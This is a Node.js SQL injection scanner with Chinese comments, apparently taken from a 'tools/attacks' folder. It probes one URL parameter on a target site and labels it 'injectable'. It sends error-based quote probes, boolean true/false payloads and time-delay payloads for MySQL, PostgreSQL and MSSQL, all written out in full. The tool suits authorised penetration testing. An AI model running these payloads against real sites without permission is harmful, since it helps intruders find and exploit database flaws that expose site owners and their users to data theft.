#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// sqli_scan.mjs — SQL 注入检测（error / boolean / time-based），零依赖 fetch
// 用法: node tools/attacks/sqli_scan.mjs "http://target/item?id=1" [--param id] [--timeout 6000] [--sleep 2000]
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const DEFAULT_PARAMS = ["id", "uid", "user", "userid", "item", "page", "cat", "category", "q", "search", "query"];

function parseArgs(argv) {
  const o = { url: "", param: "", timeoutMs: 6000, sleepMs: 2000 };
  const a = argv.slice(2);
  for (let i = 0; i < a.length; i += 1) {
    const t = a[i];
    if (t === "--param") o.param = a[++i] || "";
    else if (t === "--timeout") o.timeoutMs = Number(a[++i]) || 6000;
    else if (t === "--sleep") o.sleepMs = Number(a[++i]) || 2000;
    else if (!t.startsWith("--") && !o.url) o.url = t;
  }
  return o;
}

const args = parseArgs(process.argv);
if (!args.url) {
  console.error("用法: node tools/attacks/sqli_scan.mjs <url-with-query> [--param name] [--timeout 6000] [--sleep 2000]");
  process.exit(2);
}

const base = new URL(args.url);
const param = args.param || [...base.searchParams.keys()][0] || DEFAULT_PARAMS.find((p) => base.searchParams.has(p)) || "";
if (!param) {
  console.error("url 里没有查询参数；用 --param 指定");
  process.exit(2);
}
const origVal = base.searchParams.get(param) || "1";

function withVal(v) {
  const u = new URL(base.toString());
  u.searchParams.set(param, v);
  return u.toString();
}

async function fetchTimed(url) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), args.timeoutMs);
  const t0 = Date.now();
  try {
    const res = await fetch(url, { headers: { "user-agent": "Mozilla/5.0" }, redirect: "manual", signal: ctl.signal });
    const text = await res.text();
    return { status: res.status, len: text.length, text, ms: Date.now() - t0, ok: true };
  } catch (e) {
    return { status: 0, len: 0, text: "", ms: Date.now() - t0, ok: false, error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const ERROR_RE = /you have an error in your sql syntax|sqlstate|ora-\d{5}|postgresql.*error|unclosed quotation|mysql_fetch|mysqli|sqlite.*syntax error|near ".*": syntax error|quoted string not properly terminated|syntax error at or near|warning:\s*mysql/i;

const findings = [];
const details = [];

const baseline = await fetchTimed(withVal(origVal));
details.push({ step: "baseline", status: baseline.status, len: baseline.len, ms: baseline.ms });

// 1) error-based
const errP = await fetchTimed(withVal(origVal + "'"));
details.push({ step: "error", status: errP.status, len: errP.len });
if (ERROR_RE.test(errP.text) && !ERROR_RE.test(baseline.text)) {
  findings.push({ type: "error-based", payload: origVal + "'", status: errP.status, evidence: (ERROR_RE.exec(errP.text) || [])[0] });
}

// 2) boolean-based
const pTrue = await fetchTimed(withVal(origVal + "' AND '1'='1"));
const pFalse = await fetchTimed(withVal(origVal + "' AND '1'='2"));
details.push({ step: "boolean", trueLen: pTrue.len, falseLen: pFalse.len, trueStatus: pTrue.status, falseStatus: pFalse.status });
const baseNearTrue = Math.abs(pTrue.len - baseline.len) <= Math.max(20, baseline.len * 0.02);
const falseDiff = Math.abs(pFalse.len - pTrue.len) > Math.max(30, pTrue.len * 0.03) || pFalse.status !== pTrue.status;
if (baseNearTrue && falseDiff) {
  findings.push({ type: "boolean-based", payload: [origVal + "' AND '1'='1", origVal + "' AND '1'='2"], evidence: `len true=${pTrue.len} false=${pFalse.len}` });
}

// 3) time-based（MySQL / PostgreSQL / MSSQL）
const payloads = [
  [origVal + "' AND SLEEP(2)-- -", "mysql"],
  [origVal + "'; SELECT pg_sleep(2)-- -", "postgres"],
  [origVal + "'; WAITFOR DELAY '0:0:2'-- -", "mssql"],
];
for (const [pl, db] of payloads) {
  const r = await fetchTimed(withVal(pl));
  details.push({ step: "time-" + db, ms: r.ms, len: r.len, status: r.status });
  const extra = r.ms - baseline.ms;
  if (r.ok && r.ms >= args.sleepMs * 0.85) {
    findings.push({ type: "time-based", db, payload: pl, evidence: `baseline ${baseline.ms}ms -> ${r.ms}ms (+${extra}ms)` });
    break;
  }
  await sleep(120);
}

console.log(JSON.stringify({ ok: true, target: args.url, param, verdict: findings.length ? "injectable" : "no-finding", findings, details }, null, 2));
process.exit(findings.length ? 0 : 1);
